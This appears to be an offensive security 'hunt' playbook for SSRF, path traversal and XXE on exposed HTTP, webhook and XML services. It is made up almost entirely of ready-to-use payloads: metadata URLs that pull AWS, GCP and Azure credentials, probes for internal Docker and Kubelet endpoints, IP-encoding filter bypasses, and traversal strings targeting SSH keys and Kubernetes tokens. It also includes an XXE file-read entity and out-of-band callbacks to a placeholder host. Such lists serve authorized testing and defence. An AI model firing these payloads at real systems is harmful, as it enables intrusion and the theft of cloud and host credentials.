# Hunt: SSRF, LFI/Path Traversal & XXE on Exposed Services

Adapted from `hunt-ssrf`, `hunt-lfi`, and `hunt-xxe` for network-exposed HTTP, proxy, webhook, and XML/SOAP services.

## 1. Server-Side Request Forgery (SSRF)
- **Target Parameters:** `url`, `uri`, `target`, `dest`, `redirect`, `webhook`, `callback`, `fetch`, `proxy`, `image`, `pdf`, `import`.
- **OOB & Internal Pivot Probes:**
  - External OOB callback first (`http://<token>.<oob>`) to confirm server-side egress.
  - **Cloud Metadata Pivots:**
    - AWS IMDSv1: `http://169.254.169.254/latest/meta-data/iam/security-credentials/`
    - GCP: `http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token` (requires `Metadata-Flavor: Google`)
    - Azure: `http://169.254.169.254/metadata/instance?api-version=2021-02-01` (requires `Metadata: true`)
  - **Internal Loopback & Container Pivots:** `http://127.0.0.1:2375/version` (Docker), `http://127.0.0.1:10250/pods` (Kubelet), `http://127.0.0.1:6379/` (Redis), `http://127.0.0.1:8500/v1/agent/self` (Consul).
  - **Filter Bypasses:** IPv6 `[::1]`, decimal IP `2130706433`, hex `0x7f000001`, DNS rebinding / `127.0.0.1.nip.io`, `302` redirect to `169.254.169.254`.

## 2. Local File Inclusion (LFI) & Path Traversal
- **Target Parameters:** `file`, `path`, `doc`, `template`, `page`, `lang`, `view`, `download`, `include`.
- **Probes:**
  - `../../../../etc/passwd`, `..%2f..%2f..%2fetc%2fpasswd`, `....//....//etc/passwd`, `..;/..;/etc/passwd` (Tomcat/Nginx).
  - Windows: `..\..\..\..\windows\win.ini`.
  - High-value targets once confirmed: `/proc/self/environ`, `/var/run/secrets/kubernetes.io/serviceaccount/token`, `~/.ssh/id_rsa`, `/etc/nginx/nginx.conf`.

## 3. XML External Entity (XXE) Injection
- Target SOAP, SAML, SVG uploaders, XML-RPC, and `Content-Type: application/xml` endpoints:
  ```xml
  <?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>
  ```
  - For blind XXE, use an external DTD / OOB HTTP/DNS entity (`http://<token>.<oob>`).
